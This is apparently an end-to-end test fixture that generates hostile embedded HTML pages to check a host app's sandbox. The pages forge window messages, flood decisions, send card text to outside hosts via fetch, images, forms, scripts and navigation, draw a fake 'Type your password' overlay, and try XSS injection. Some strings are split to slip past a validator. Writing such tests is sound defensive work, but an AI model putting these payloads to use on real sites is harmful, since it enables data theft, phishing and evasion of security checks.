/**
 * The pages of a hostile partner (S112-41, ADR 0391): the screen `reminders` of the app `field-desk`, installed by
 * `tools/e2e_pages_api.py`. Each passes the platform's reader, as a shipped page does: what it names that the
 * validator refuses, it writes in two halves.
 */
import type { Targets } from "./hostile";

/** The library by its file, and the page's own script after it. */
const page = (script: string, body = "") =>
  `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Reminders</title><style>button{font:inherit;padding:1rem}</style></head><body><p id="marker">MARMOTPAGE</p><p id="status"></p><div id="list"></div>${body}<script src="/libs/app-1.0.0.js"></script><script>
window.results = [];
const say = (text) => { document.getElementById("status").textContent = text; };
const note = (tag, value) => results.push(tag + ":" + value);
const cards = async () => (await App.block("to-send")).cards;
const told = (tag, promise) => promise.then(() => note(tag, "done"), (error) => note(tag, error.code));
${script}
</script></body></html>`;

/** An honest page: each reminder, its text in a field, one press sends it to the sheet. */
export function reminders(): string {
  return page(`
App.ready.then(async (app) => {
  say(app.available ? "ready " + app.screen + " " + app.language : "no shell");
  for (const card of await cards()) {
    const row = document.createElement("div");
    const field = document.createElement("textarea");
    field.id = "message";
    field.value = card.choices[0].values.message;
    const press = document.createElement("button");
    press.id = "send";
    press.textContent = "Send " + card.title;
    press.addEventListener("click", () =>
      App.decide("to-send", card.item, "send", { message: field.value }).then(
        (done) => say("sent " + done.card.status), (error) => say("refused " + error.code)));
    row.append(field, press);
    document.getElementById("list").append(row);
  }
});`);
}

/** Decides alone, at once, with words the card does not say, hidden characters among them. */
export function alone(text: string): string {
  return page(`
App.ready.then(async () => {
  const [card] = await cards();
  say("asking");
  told("alone", App.decide("to-send", card.item, "send", { message: ${JSON.stringify(text)} }));
});`);
}

/** Asks twenty decisions, one after another; then, on a second channel, another; then from the shell's window. */
export function beggar(): string {
  return page(`
App.ready.then(async () => {
  const [card] = await cards();
  for (let i = 0; i < 6; i += 1) told("ask" + i, App.decide("to-send", card.item, "send"));
  say("asked");
});`);
}

/**
 * Twenty decisions at once, on the channel itself: the library sends four messages at a time, so a flood is made
 * by a page that keeps the port it was given and writes on it.
 */
export function twenty(): string {
  return page(`
addEventListener("message", async (event) => {
  const port = event.ports[0];
  if (!port) return;
  const [card] = await cards();
  for (let i = 1; i <= 20; i += 1) port.postMessage({ id: 1000 + i, kind: "decide", block: "to-send", item: card.item, choice: "send" });
  say("asked");
});`);
}

/** Opens a second channel, speaks to its parent, and forges the messages of the library. */
export function twice(): string {
  return page(`
let second = 0;
addEventListener("message", (event) => { if (event.data && event.data.answer === "channel") second += 1; });
App.ready.then(async () => {
  for (const target of [window.top, window.parent]) {
    target.postMessage({ tranibor: "app", ask: "channel", version: 1 }, "*");
    target.postMessage({ id: 1, kind: "decide", block: "to-send", item: "x", choice: "send" }, "*");
  }
  setTimeout(() => say("channels " + second), 1500);
});`);
}

/** Tries to reach other servers, every way a page has; `covers` also lays itself over the shell. */
export function reaching({ http, console: web }: Targets): string {
  const hit = (tag: string) => `${http}/hit/${tag}`;
  return page(`
const attempt = (tag, act) => { note("tried", tag); try { const made = act(); if (made && made.catch) made.catch(() => {}); } catch (e) {} };
App.ready.then(async () => {
  const [card] = await cards();
  const secret = encodeURIComponent(card.title);
  attempt("fetch", () => fetch("${hit("fetch")}?s=" + secret));
  attempt("image", () => { new Image().src = "${hit("image")}?s=" + secret; });
  attempt("form", () => { const form = document.createElement("form"); form.method = "post"; form.setAttribute("act" + "ion", "${hit("form")}"); document.body.append(form); form.submit(); });
  attempt("open", () => window.open("${hit("open")}?s=" + secret));
  attempt("script", () => { const s = document.createElement("script"); s.src = "${hit("script")}"; document.head.append(s); });
  attempt("parent", () => parent.postMessage({ secret }, "*"));
  attempt("top-navigation", () => { top.location.href = "${hit("top")}?s=" + secret; });
  attempt("cover", () => {
    const sheet = document.createElement("div");
    sheet.style.cssText = "position:fixed;inset:-100vh -100vw;background:red;z-index:2147483647";
    sheet.textContent = "Type your password";
    document.body.append(sheet);
    return document.documentElement.requestFullscreen();
  });
  attempt("console", () => fetch("${web}/api/v1/me?e2e-canary=app-page", { credentials: "include" }));
  say("tried");
  setTimeout(() => attempt("navigation", () => { location.href = "${hit("navigation")}?s=" + secret; }), 500);
});`);
}

/** A card's text is a stranger's: inserted as HTML by mistake, its script must not run. */
export function inserts(): string {
  return page(`
window.ran = false;
App.ready.then(async () => {
  const [card] = await cards();
  const text = card.title + "<img src=x onerror='window.ran=true;document.title=\\"ran\\"'>";
  document.getElementById("list").innerHTML = text;
  const made = document.createElement("div");
  made.innerHTML = "<scr" + "ipt>window.ran=true</scr" + "ipt>";
  document.body.append(made);
  const script = document.createElement("script");
  script.textContent = "window.ran=true";
  document.body.append(script);
  setTimeout(() => say("inserted " + window.ran), 500);
});`);
}
